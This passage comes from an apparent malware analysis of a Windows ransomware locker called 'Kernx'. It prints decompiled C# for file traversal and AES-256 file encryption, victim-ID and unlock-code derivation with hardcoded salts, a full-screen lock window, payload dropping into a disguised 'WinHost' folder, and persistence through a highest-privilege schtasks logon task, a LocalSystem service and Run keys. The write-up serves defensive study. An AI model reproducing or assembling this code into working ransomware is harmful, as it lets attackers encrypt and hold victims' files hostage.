        if (StringShim.Equals(fullPath, CallProxy.Targets[453 /*Path.GetFullPath*/](CallProxy.Targets[311 /*Application.ExecutablePath*/]()), StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }
        if (StringShim.Equals(fullPath, CallProxy.Targets[453 /*Path.GetFullPath*/](Program.ExcludedPath), StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }
        if (StringShim.EndsWith(fullPath, ".wlkr.tmp", StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }
    }
    catch
    {
    }
    return false;
}
```

Directory traversal uses an explicit stack rather than recursive calls.
Enumeration errors are silently ignored, and directories marked with
`FileAttributes.ReparsePoint` are **not traversed**. This excludes
reparse points such as junctions and symbolic links:

``` csharp
private static void WalkDirectoryTree(string rootPath, Action<string> onFile)  // was 3C2D1B34
{
    Stack<string> stack = new Stack<string>();
    stack.Push(rootPath);
    while (stack.Count > 0)
    {
        string directory = stack.Pop();
        try
        {
            foreach (string file in CallProxy.Targets[261 /*Directory.EnumerateFiles*/](directory))
            {
                try
                {
                    onFile(file);
                }
                catch
                {
                }
            }
        }
        catch
        {
        }
        try
        {
            foreach (string subDirectory in CallProxy.Targets[406 /*Directory.EnumerateDirectories*/](directory))
            {
                try
                {
                    if ((CallProxy.Targets[317 /*File.GetAttributes*/](subDirectory) & FileAttributes.ReparsePoint) == (FileAttributes)0)
                    {
                        stack.Push(subDirectory);
                    }
                }
                catch
                {
                }
            }
        }
        catch
        {
        }
    }
}
```

**Per-file callback.** Each file is checked against the exclusion rules
before encryption. Errors are logged with the affected path:

``` csharp
// Token: 0x060000D0 RID: 208 RVA: 0x001749C4 File Offset: 0x00172DC4
internal void EncryptOne(string path)  // was DA9FEF94
{
    if (FormWinlocker.ShouldSkipPath(path))
    {
        return;
    }
    try
    {
        this.form.cipher.EncryptFile(path);
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("encrypt ", path, ": ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
    int num = this.processedCount + 1;
    this.processedCount = num;
    FormWinlocker.ThrottleEveryNFiles(num);
}
```

### 1.6 Unlock and uninstall

**Lock-screen state during decryption.** While decryption is in
progress, the submit button and code-entry field are disabled, and the
countdown label is replaced with the decryption status:

``` csharp
private void ShowDecryptingState()  // was 2209F5A0
{
    this.isBusy = true;
    CallProxy.Targets[253 /*Enabled=*/](this.submitButton, false);
    CallProxy.Targets[253 /*Enabled=*/](this.codeTextBox, false);
    CallProxy.Targets[361 /*Text=*/](this.countdownLabel, Localization.DecryptingText);
}
```

**Uninstallation after a correct code.** The routine removes the
service, terminates both watchdog processes, releases or closes the
session mutex, removes the configured autoruns, stops the background
component, clears the countdown state, and deletes the `WinHost`
installation directory:

``` csharp
private void UninstallLocker()  // was 3480B794
{
    Persistence.RemoveService();
    FormWinlocker.KillProcessesByName("winhostctl");
    FormWinlocker.KillProcessesByName("winhostmon");
    try
    {
        Mutex mutex = FormWinlocker.sessionMutex;
        if (mutex != null)
        {
            MutexShim.ReleaseOrClose(mutex);
        }
        FormWinlocker.sessionMutex = null;
    }
    catch
    {
    }
    Persistence.RemoveAutoruns();
    this.backgroundComponent.Stop();
    CountdownTimer countdownRef = this.countdown;
    if (countdownRef != null)
    {
        countdownRef.StopAndClear();
    }
    Persistence.DeleteInstallFolder();
}
```

``` csharp
private static void KillProcessesByName(string processName)  // was 36135E3C
{
    try
    {
        foreach (Process process in CallProxy.Targets[382 /*Process.GetProcessesByName*/](processName))
        {
            try
            {
                CallProxy.Targets[156 /*Process.Kill*/](process);
            }
            catch
            {
            }
        }
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("kill ", processName, " failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
}
```

`StopLockEnforcement` removes the keyboard hook, makes one call whose
target is not determinable
and pauses the countdown:

``` csharp
private void StopLockEnforcement()  // was 2A0685AC
{
    KeyboardHook.Uninstall();
    UnresolvedShim1.Call();
    CountdownTimer countdownRef = this.countdown;
    if (countdownRef == null)
    {
        return;
    }
    countdownRef.PauseAndSave();
}
```

------------------------------------------------------------------------

## 2. `VideoBackgroundForm` (was `29ABA196`) - background video window

This component creates a borderless window covering the **primary screen
only**. It hosts a Windows Media Player ActiveX control
(`MediaPlayerControl`, named `wmpPlayer`; **\[inferred\]** from the
control name and the `EndInit()` initialization pattern).

``` csharp
public VideoBackgroundForm()
{
    CallProxy.Targets[168 /*Form..ctor*/](this);
    CallProxy.Targets[242 /*FormBorderStyle=*/](this, FormBorderStyle.None);
    CallProxy.Targets[319 /*StartPosition=*/](this, FormStartPosition.Manual);
    CallProxy.Targets[293 /*ShowInTaskbar=*/](this, false);
    CallProxy.Targets[210 /*BackColor=*/](this, CallProxy.Targets[59]());
    CallProxy.Targets[223 /*TopMost=*/](this, true);
    CallProxy.Targets[294 /*Bounds=*/](this, CallProxy.Targets[310 /*Screen.Bounds*/](CallProxy.Targets[76 /*Screen.PrimaryScreen*/]()));
}
```

The video window is configured not to take focus or activation.
`ShowWithoutActivation` returns `true`, while `CreateParams` adds
`0x08000000` (`WS_EX_NOACTIVATE`) to the window's extended style:

``` csharp
protected override bool ShowWithoutActivation  // was 63889ABD
{
    get
    {
        return true;
    }
}

// Token: 0x1700001B RID: 27
// (get) Token: 0x06000117 RID: 279 RVA: 0x0016C4FC File Offset: 0x0016A8FC
protected override CreateParams CreateParams  // was E9837DB1
{
    get
    {
        object createParams = CallProxy.Targets[91 /*base.CreateParams*/](this);
        CreateParamsShim.SetExStyle(createParams, CreateParamsShim.GetExStyle(createParams) | 134217728);
        return createParams;
    }
}
```

**Player creation.** The media player control is docked to fill the
entire video window. The routine also writes progress messages to the
application log:

``` csharp
private void CreatePlayer()  // was 311F2AB6
{
    Program.LogProgress("video player create begin");
    MediaPlayerControl newPlayer = new MediaPlayerControl();
    ControlShim.SetBackColor(newPlayer, CallProxy.Targets[59]());
    ControlShim.SetDock(newPlayer, DockStyle.Fill);
    ControlShim.SetName(newPlayer, "wmpPlayer");
    ControlShim.SetTabIndex(newPlayer, 0);
    MediaPlayerControl playerRef = newPlayer;
    CallProxy.Targets[118 /*Controls*/](this).Add(playerRef);
    playerRef.EndInit();
    this.player = playerRef;
    Program.LogProgress("video player created");
}
```

`OnShown()` first calls the base implementation and then schedules
`BeginStartPlayback()` through `BeginInvoke()`. That method starts an
asynchronous state machine (`VideoShownStateMachine`). 

``` csharp
protected override void OnShown(EventArgs e)
{
    CallProxy.Targets[64 /*base.OnShown*/](this, e);
    CallProxy.Targets[93 /*BeginInvoke*/](this, CallProxy.Targets[284 /*new Action*/](this, ldftn(BeginStartPlayback)));
}

// Token: 0x0600011B RID: 283 RVA: 0x00177020 File Offset: 0x00175420
private void BeginStartPlayback()  // was 75288F85
{
    VideoBackgroundForm.VideoShownStateMachine stateMachine;
    stateMachine.builder = CallProxy.Targets[36 /*AsyncVoidMethodBuilder.Create*/]();
    stateMachine.form = this;
    stateMachine.state = -1;
    stateMachine.builder.Start<VideoBackgroundForm.VideoShownStateMachine>(ref stateMachine);
}
```

A 200 ms timer periodically checks whether the media player has entered
the playing state. Once playback is detected, it logs `video playing`
and stops and disposes the timer:

``` csharp
private void StartPlayingWatcher()  // was 262B373A
{
    if (this.playingWatcherTimer != null)
    {
        return;
    }
    object timer = CallProxy.Targets[221 /*new Timer*/]();
    TimerShim.SetInterval(timer, 200);
    this.playingWatcherTimer = timer;
    CallProxy.Targets[256 /*Timer.Tick+=*/](this.playingWatcherTimer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnWatcherTick)));
    CallProxy.Targets[452 /*Timer.Start*/](this.playingWatcherTimer);
}

// Token: 0x0600011E RID: 286 RVA: 0x0016C574 File Offset: 0x0016A974
private void CheckPlaying()  // was FD09D1A9
{
    if (!this.IsPlaying)
    {
        return;
    }
    TimerShim.Stop(this.playingWatcherTimer);
    CallProxy.Targets[68 /*Dispose*/](this.playingWatcherTimer);
    this.playingWatcherTimer = null;
    Program.LogProgress("video playing");
}
```

`IsPlaying` queries the media player's playback state. If that query
throws an exception, the error is recorded as `playState failed:` and
the property returns `false`:

``` csharp
private bool IsPlaying  // was 96BA3005
{
    get
    {
        if (this.player == null)
        {
            return false;
        }
        bool playing;
        try
        {
            playing = this.player.IsPlaying;
        }
        catch (Exception ex)
        {
            Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("playState failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
            playing = false;
        }
        return playing;
    }
}
```

------------------------------------------------------------------------

## 3. `VictimIdentity` (was `1DAEE91E`) - victim ID and unlock code

This component generates and stores an eight-character hexadecimal
victim identifier, then derives the unlock code from that identifier.
The following constants define the current and legacy storage paths and
the prefix used by the current format:

``` csharp
// Token: 0x04000006 RID: 6
private const string CodeSaltValue = "KernX_Lab";  // was 963D2B3D

// Token: 0x04000007 RID: 7
private static readonly string IdFilePath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\sys_id.dat";  // was A7B53CA1

// Token: 0x04000008 RID: 8
private static readonly string LegacyIdFilePath = "C:\\ProgramData\\KernX\\sys_id.dat";  // was EA880500
```

### 3.1 ID lookup order

``` csharp
public static string GetVictimId()  // was C2B969AB
{
    string result;
    try
    {
        string storedValue = VictimIdentity.ReadStoredId();
        if (VictimIdentity.IsPrefixedId(storedValue))
        {
            result = CallProxy.Targets[296 /*Substring(start)*/](storedValue, CallProxy.Targets[214 /*String.Length*/]("HW:"));
        }
        else if (VictimIdentity.IsEightHexChars(storedValue))
        {
            Program.LogEvent("hardware id: legacy value kept");
            result = storedValue;
        }
        else
        {
            string hardwareId = VictimIdentity.ComputeHardwareId();
            if (hardwareId != null)
            {
                VictimIdentity.StoreId(hardwareId);
                result = hardwareId;
            }
            else
            {
                string machineGuidId = VictimIdentity.ComputeMachineGuidId();
                if (machineGuidId != null)
                {
                    Program.LogEvent("hardware id: WMI unavailable, MachineGuid used");
                    VictimIdentity.StoreId(machineGuidId);
                    result = machineGuidId;
                }
                else
                {
                    string randomId = VictimIdentity.CreateRandomId();
                    Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("hardware id: random fallback ", randomId));
                    VictimIdentity.StoreId(randomId);
                    result = randomId;
                }
            }
        }
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("hardware id failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
        result = "00000000";
    }
    return result;
}
```

1.  Read `sys_id.dat`. If it is `HW:` + 8 hex, use the 8 hex. If it is a
    bare 8-hex string (older builds), use it as is.
2.  If empty, read the legacy `C:\ProgramData\KernX\sys_id.dat` and
    migrate it to the new path:

``` csharp
private static string ReadStoredId()  // was 8BBBCA97
{
    string current = FileShim.ReadAllText(VictimIdentity.IdFilePath);
    if (!CallProxy.Targets[115 /*IsNullOrEmpty*/](current))
    {
        return current;
    }
    string legacy = FileShim.ReadAllText(VictimIdentity.LegacyIdFilePath);
    if (CallProxy.Targets[115 /*IsNullOrEmpty*/](legacy))
    {
        return CallProxy.Targets[340 /*String.Empty*/]();
    }
    VictimIdentity.WriteIdFile(legacy);
    Program.LogEvent("hardware id migrated from legacy path");
    return legacy;
}
```

3.  Otherwise hash the hardware values and store `HW:<id>`.
4.  If hardware gives nothing, try the MachineGuid-only fallback, then a
    random 4-byte ID.
5.  Any exception returns the literal `00000000`.

### 3.2 Hardware string

``` csharp
private static string ComputeHardwareId()  // was A1AAAD0A
{
    List<string> hardwareParts = new List<string>();
    VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT ProcessorId FROM Win32_Processor", "ProcessorId"));
    VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT SerialNumber FROM Win32_BaseBoard", "SerialNumber"));
    VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT SerialNumber FROM Win32_BIOS", "SerialNumber"));
    VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT UUID FROM Win32_ComputerSystemProduct", "UUID"));
    VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.ReadMachineGuid());
    if (hardwareParts.Count == 0)
    {
        return null;
    }
    return VictimIdentity.HashToIdHex(StringShim.Join("|", hardwareParts));
}
```

The routine queries five values: `Win32_Processor.ProcessorId`,
`Win32_BaseBoard.SerialNumber`, `Win32_BIOS.SerialNumber`,
`Win32_ComputerSystemProduct.UUID`, and
`HKLM\SOFTWARE\Microsoft\Cryptography\MachineGuid` (64-bit registry
view). Accepted values are trimmed, **converted to lower case**, and
joined with `|`. WMI queries use a five-second timeout.

**Hardware-value filtering.** A value is rejected if it is empty,
shorter than four characters after trimming, present in the placeholder
blacklist (case-insensitive matching is **\[inferred\]**), or consists
entirely of `0`, `F`, `f`, `-`, and space characters:

``` csharp
private static bool IsUsableHardwareValue(string rawValue)  // was C222B3A1
{
    if (CallProxy.Targets[109 /*IsNullOrEmpty*/](rawValue))
    {
        return false;
    }
    string trimmed = StringShim.Trim(rawValue);
    if (CallProxy.Targets[215 /*String.Length*/](trimmed) < 4)
    {
        return false;
    }
    if (VictimIdentity.PlaceholderValues.Contains(trimmed))
    {
        return false;
    }
    bool hasRealCharacter = false;
    string chars = trimmed;
    for (int i = 0; i < CallProxy.Targets[215 /*String.Length*/](chars); i++)
    {
        char c = StringShim.GetChar(chars, i);
        if (c != '0' && c != 'F' && c != 'f' && c != '-' && c != ' ')
        {
            hasRealCharacter = true;
            break;
        }
    }
    return hasRealCharacter;
}
```

The placeholder blacklist:

``` csharp
private static readonly HashSet<string> PlaceholderValues = new HashSet<string>(CallProxy.Targets[102 /*StringComparer*/]())  // was B3A09CBC
{
    "0", "none", "unknown", "default string", "to be filled by o.e.m.", "system serial number", "base board serial number", "not specified", "not applicable", "n/a",
    "na", "oem", "chassis serial number", "asset tag"
};
```

The resulting identifier is the first four bytes of the SHA-256 digest,
represented as eight lower-case hexadecimal characters:

``` csharp
private static string HashToIdHex(string input)  // was EB211810
{
    string id;
    using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
    {
        id = CallProxy.Targets[385 /*ToLower*/](CallProxy.Targets[428 /*String.Replace*/](CallProxy.Targets[435 /*BitConverter.ToString(range)*/](CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), input)), 0, 4), "-", ""));
    }
    return id;
}
```

The MachineGuid-only fallback hashes `"machine-guid|" + guid`. Under
normal conditions, this fallback is **effectively unreachable**: the
primary hardware-ID routine already includes MachineGuid and applies the
same validation. If the primary routine returns no usable values,
MachineGuid should also fail the fallback's validation. A transient
failure between the two registry reads is one possible exception:

``` csharp
private static string ComputeMachineGuidId()  // was B0870514
{
    string machineGuid = VictimIdentity.ReadMachineGuid();
    if (!VictimIdentity.IsUsableHardwareValue(machineGuid))
    {
        return null;
    }
    return VictimIdentity.HashToIdHex(StringShim.Concat("machine-guid|", machineGuid));
}
```

### 3.3 Unlock code

``` csharp
public static string ComputeUnlockCode(string victimId)  // was 153D7D9E
{
    if (CallProxy.Targets[109 /*IsNullOrEmpty*/](victimId))
    {
        victimId = "00000000";
    }
    string saltedId = StringShim.Concat(StringShim.ChangeCase(StringShim.Trim(victimId)), VictimIdentity.CodeSalt);
    string code;
    using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
    {
        code = CallProxy.Targets[332 /*ToUpper*/](CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[428 /*String.Replace*/](CallProxy.Targets[130 /*BitConverter.ToString*/](CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), saltedId))), "-", ""), 0, 8));
    }
    return code;
}
```

The unlock code is derived as `SHA256(normalise(ID) + "KernX_Lab")`. The
first eight hexadecimal characters of the digest are returned in **upper
case**. `normalise` is two helper calls: `StringShim.Trim`, then
`StringShim.ChangeCase`.

------------------------------------------------------------------------

## 4. `FileCipher` (was `86A28B34`) - file cipher

This component encrypts and decrypts individual files. Its AES-256 key
is derived by calculating `SHA256(ID + "KernX_Salt_2026")`, producing a
32-byte key. The victim ID is used **exactly as stored**, without case
normalization:

``` csharp
public FileCipher(string victimId)
{
    CallProxy.Targets[324 /*object..ctor*/](this);
    using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
    {
        this.key = CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), CallProxy.Targets[2 /*Concat2*/](victimId, "KernX_Salt_2026")));
    }
}
```

**Encryption.** The routine skips files that do not exist and files that
already contain the `WLKR` header. It writes the header, a 16-byte IV,
and AES-256-CBC ciphertext using PKCS7 padding to a temporary file named
`<file>.wlkr.tmp`. Data is copied in 128 KiB blocks. Once encryption
completes, the temporary file replaces the original. If an exception
occurs, the temporary file is deleted:

``` csharp
public void EncryptFile(string path)  // was 71BFBD8C
{
    string tempPath = CallProxy.Targets[2 /*Concat2*/](path, ".wlkr.tmp");
    try
    {
        if (CallProxy.Targets[303 /*File.Exists*/](path))
        {
            FileCipher.TryDelete(tempPath);
            if (!FileCipher.HasMagicHeader(path))
            {
                using (Aes aes = AesShim.Create())
                {
                    CallProxy.Targets[451 /*Aes.Key=*/](aes, this.key);
                    CallProxy.Targets[288 /*Aes.Mode=*/](aes, CipherMode.CBC);
                    CallProxy.Targets[455 /*Aes.Padding=*/](aes, PaddingMode.PKCS7);
                    CallProxy.Targets[12 /*GenerateIV*/](aes);
                    using (FileStream input = CallProxy.Targets[302 /*new FileStream*/](path, FileMode.Open, FileAccess.Read, FileShare.Read))
                    {
                        using (FileStream output = CallProxy.Targets[302 /*new FileStream*/](tempPath, FileMode.Create, FileAccess.Write, FileShare.None))
                        {
                            CallProxy.Targets[461 /*Stream.Write*/](output, FileCipher.Magic, 0, FileCipher.Magic.Length);
                            CallProxy.Targets[461 /*Stream.Write*/](output, CallProxy.Targets[46 /*Aes.IV*/](aes), 0, CallProxy.Targets[46 /*Aes.IV*/](aes).Length);
                            using (CryptoStream cryptoStream = CallProxy.Targets[105 /*new CryptoStream(write)*/](output, CallProxy.Targets[1 /*CreateEncryptor*/](aes), CryptoStreamMode.Write, true))
                            {
                                CallProxy.Targets[38 /*Stream.CopyTo*/](input, cryptoStream, 131072);
                            }
                        }
                    }
                }
                FileCipher.ReplaceOriginal(tempPath, path);
            }
        }
    }
    catch
    {
        FileCipher.TryDelete(tempPath);
    }
}
```

**Decryption.** The routine reads the 16-byte IV immediately after the
four-byte magic header, then streams the remaining data through the AES
decryptor:

``` csharp
public void DecryptFile(string path)  // was 5687C4A4
{
    string tempPath = CallProxy.Targets[2 /*Concat2*/](path, ".wlkr.tmp");
    try
    {
        if (CallProxy.Targets[303 /*File.Exists*/](path))
        {
            FileCipher.TryDelete(tempPath);
            if (FileCipher.HasMagicHeader(path))
            {
                using (FileStream input = FileStreamShim.Open(path, FileMode.Open, FileAccess.Read, FileShare.Read))
                {
                    byte[] iv = new byte[16];
                    CallProxy.Targets[162 /*Stream.Seek*/](input, (long)FileCipher.Magic.Length, SeekOrigin.Begin);
                    FileCipher.ReadFully(input, iv, iv.Length);
                    using (Aes aes = CallProxy.Targets[301 /*Aes.Create*/]())
                    {
                        CallProxy.Targets[451 /*Aes.Key=*/](aes, this.key);
                        CallProxy.Targets[264 /*Aes.IV=*/](aes, iv);
                        CallProxy.Targets[288 /*Aes.Mode=*/](aes, CipherMode.CBC);
                        CallProxy.Targets[455 /*Aes.Padding=*/](aes, PaddingMode.PKCS7);
                        using (FileStream output = CallProxy.Targets[302 /*new FileStream*/](tempPath, FileMode.Create, FileAccess.Write, FileShare.None))
                        {
                            using (CryptoStream cryptoStream = CallProxy.Targets[6 /*new CryptoStream(read)*/](input, CallProxy.Targets[29 /*CreateDecryptor*/](aes), CryptoStreamMode.Read))
                            {
                                CallProxy.Targets[38 /*Stream.CopyTo*/](cryptoStream, output, 131072);
                            }
                        }
                    }
                }
                FileCipher.ReplaceOriginal(tempPath, path);
            }
        }
    }
    catch
    {
        FileCipher.TryDelete(tempPath);
    }
}
```

**Encrypted-file detection.** A file is treated as already encrypted if
it is at least 20 bytes long and its first four bytes match `WLKR`:

``` csharp
private static bool HasMagicHeader(string path)  // was 322A750E
{
    bool result;
    try
    {
        using (FileStream fileStream = CallProxy.Targets[302 /*new FileStream*/](path, FileMode.Open, FileAccess.Read, FileShare.Read))
        {
            if (CallProxy.Targets[25 /*Stream.Length*/](fileStream) < 20L)
            {
                result = false;
            }
            else
            {
                byte[] header = new byte[FileCipher.Magic.Length];
                if (FileCipher.ReadFully(fileStream, header, header.Length) != header.Length)
                {
                    result = false;
                }
                else
                {
                    for (int i = 0; i < FileCipher.Magic.Length; i++)
                    {
                        if (header[i] != FileCipher.Magic[i])
                        {
                            return false;
                        }
                    }
                    result = true;
                }
            }
        }
    }
    catch
    {
        result = false;
    }
    return result;
}
```

`Magic` is the header, the ASCII bytes `WLKR`:

``` csharp
private static readonly byte[] Magic = CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[427 /*Encoding.ASCII*/](), "WLKR");  // was A29CFFBD
```

**Replacing the original file.** Before replacement, the routine
attempts to remove the read-only attribute. It then calls
`File.Replace()` and falls back to copying the temporary file over the
original and deleting the temporary file if replacement fails. The
original file's previous data may remain recoverable from unallocated
space, depending on the filesystem, storage device, and subsequent disk
activity.

``` csharp
private static void ReplaceOriginal(string tempPath, string originalPath)  // was 27A1B281
{
    try
    {
        FileAttributes fileAttributes = CallProxy.Targets[317 /*File.GetAttributes*/](originalPath);
        if ((fileAttributes & FileAttributes.ReadOnly) != (FileAttributes)0)
        {
            CallProxy.Targets[322 /*File.SetAttributes*/](originalPath, fileAttributes & ~FileAttributes.ReadOnly);
        }
    }
    catch
    {
    }
    try
    {
        CallProxy.Targets[309 /*File.Replace*/](tempPath, originalPath, null, true);
    }
    catch
    {
        CallProxy.Targets[341 /*File.Copy*/](tempPath, originalPath, true);
        FileCipher.TryDelete(tempPath);
    }
}
```

------------------------------------------------------------------------

## 5. `Persistence` (was `8618DB89`) - install and removal of autoruns

This component installs and removes the persistence mechanisms used by
the malware. The following constants define the installation paths,
scheduled-task name, and service name:

``` csharp
public const string InstallDirectory = "C:\\ProgramData\\Microsoft\\Windows\\WinHost";  // was 51B0F187

// Token: 0x04000076 RID: 118
public const string MainExePath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe";  // was 27968BB9

// Token: 0x04000077 RID: 119
public const string TempExePath = "C:\\Windows\\Temp\\winhostsvc.exe";  // was 65AA6E0D

// Token: 0x04000078 RID: 120
public const string ProgramDataExePath = "C:\\ProgramData\\Microsoft\\Windows\\winhost.exe";  // was 5A19D527

// Token: 0x04000079 RID: 121
public const string LauncherPath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winsvc.exe";  // was 1D8DC897

// Token: 0x0400007A RID: 122
public const string WatchdogPath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostctl.exe";  // was B42877A2

// Token: 0x0400007B RID: 123
public const string Watchdog2Path = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostmon.exe";  // was C1A616AE

// Token: 0x0400007C RID: 124
public const string TaskName = "WindowsHostMaintenance";  // was 4F0102B7

// Token: 0x0400007D RID: 125
public const string ServiceName = "WinHostSvc";  // was 4B97B1AD

// Token: 0x0400007E RID: 126
internal const string WatchdogProcessName = "winhostctl";  // was 88266F12
```

### 5.1 File drops

`DropFiles()` creates several copies of the locker and extracts three
additional payloads from assembly manifest resources. Their resource
names are `Winlocker___2_Kernx_.Payload.launcher.exe`,
`...watchdog.exe`, and `...watchdog2.exe` (not been examined). 

``` csharp
public static void DropFiles()  // was BD2E3095
{
    string selfPath = CallProxy.Targets[311 /*Application.ExecutablePath*/]();
    Persistence.LinkOrCopySelf(selfPath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe");
    Persistence.LinkOrCopySelf(selfPath, CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\Windows\\Temp\\winhostsvc.exe"), "C:\\Windows\\Temp\\winhostsvc.exe");
    Persistence.LinkOrCopySelf(selfPath, CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\ProgramData\\Microsoft\\Windows\\winhost.exe"), "C:\\ProgramData\\Microsoft\\Windows\\winhost.exe");
    string selfDirectory = PathShim.GetDirectoryName(selfPath);
    Persistence.DropPayload(selfDirectory, "launcher.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winsvc.exe", "Winlocker___2_Kernx_.Payload.launcher.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
    Persistence.DropPayload(selfDirectory, "watchdog.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostctl.exe", "Winlocker___2_Kernx_.Payload.watchdog.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
    Persistence.DropPayload(selfDirectory, "watchdog2.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostmon.exe", "Winlocker___2_Kernx_.Payload.watchdog2.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
}
```

`DropPayload()` first checks whether a corresponding file
(`launcher.exe`, `watchdog.exe`, or `watchdog2.exe`) exists beside the
running executable. If so, it copies that file to the target location.
Otherwise, it reads the payload from the assembly resource, writes it to
`<target>.tmp`, and replaces the target when the existing file is absent
or has a different size:

``` csharp
private static void DropPayload(string sourceDirectory, string localFileName, string targetPath, string resourceName, string targetDirectory)  // was 22BB70B2
{
    try
    {
        string localCopy = CallProxy.Targets[306 /*Path.Combine*/](sourceDirectory, localFileName);
        if (CallProxy.Targets[303 /*File.Exists*/](localCopy))
        {
            Persistence.CopyIfDifferent(localCopy, targetDirectory, targetPath);
        }
        else
        {
            byte[] payloadBytes = Program.ReadEmbeddedResource(resourceName);
            if (payloadBytes != null && payloadBytes.Length != 0)
            {
                if (!FileShim.Exists(targetPath) || CallProxy.Targets[170 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](targetPath)) != (long)payloadBytes.Length)
                {
                    DirectoryShim.CreateDirectory(targetDirectory);
                    string tempPath = CallProxy.Targets[2 /*Concat2*/](targetPath, ".tmp");
                    CallProxy.Targets[200 /*File.WriteAllBytes*/](tempPath, payloadBytes);
                    try
                    {
                        if (CallProxy.Targets[303 /*File.Exists*/](targetPath))
                        {
                            CallProxy.Targets[15 /*File.Delete*/](targetPath);
                        }
                    }
                    catch
                    {
                    }
                    FileShim.Move(tempPath, targetPath);
                }
            }
        }
    }
    catch
    {
    }
}
```

`LinkOrCopySelf()` attempts to create a hard link to the source file. If
that fails, it attempts to link to the canonical copy in the `WinHost`
directory. If both hard-link attempts fail, it falls back to a normal
file copy:

``` csharp
private static void LinkOrCopySelf(string sourcePath, string targetDirectory, string targetPath)  // was 820020A3
{
    try
    {
        CallProxy.Targets[260 /*Directory.CreateDirectory*/](targetDirectory);
        if (!CallProxy.Targets[303 /*File.Exists*/](targetPath) || CallProxy.Targets[289 /*long !=*/](CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](sourcePath)), CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](targetPath))))
        {
            try
            {
                if (CallProxy.Targets[303 /*File.Exists*/](targetPath))
                {
                    CallProxy.Targets[15 /*File.Delete*/](targetPath);
                }
            }
            catch
            {
            }
            if (!Persistence.CreateHardLink(targetPath, sourcePath, CallProxy.Targets[243 /*IntPtr.Zero*/]()))
            {
                if (Persistence.IsSamePath(sourcePath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") || !CallProxy.Targets[303 /*File.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") || !Persistence.CreateHardLink(targetPath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", CallProxy.Targets[243 /*IntPtr.Zero*/]()))
                {
                    FileShim.Copy(sourcePath, targetPath, true);
                }
            }
        }
    }
    catch
    {
    }
}
```

### 5.2 Autoruns

During normal startup, the malware installs a scheduled task, a Windows
service, and registry Run values. In Safe Mode, it installs the service
and Run values but does not create the scheduled task:

``` csharp
public static void InstallNormal()  // was 448BD896
{
    Persistence.CreateScheduledTask();
    Persistence.InstallService();
    Persistence.WriteRunValues();
}

// Token: 0x06000072 RID: 114 RVA: 0x0000236C File Offset: 0x0000076C
public static void InstallSafeMode()  // was BF0DEE9C
{
    Persistence.InstallService();
    Persistence.WriteRunValues();
}
```

**Scheduled task.** The task is configured to run at logon with the
highest available privileges. The `/f` switch forces creation or
replacement if a task with the same name already exists:

``` csharp
private static void CreateScheduledTask()  // was FDBF19BA
{
    string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
    Persistence.RunHidden("schtasks.exe", CallProxy.Targets[39 /*Concat3*/]("/create /sc onlogon /tn \"WindowsHostMaintenance\" /tr ", quotedExePath, " /rl highest /f"));
}
```

`InstallService()` configures the service to run as `LocalSystem`, start
automatically, and restart after five seconds following failure (up to
three configured restart actions). Its Russian description translates to
"Provides support for host processes and Windows system components." The
service is created only if `...\WinHost\winhost.exe` exists:

``` csharp
public static void InstallService()  // was 6A28ED25
{
    try
    {
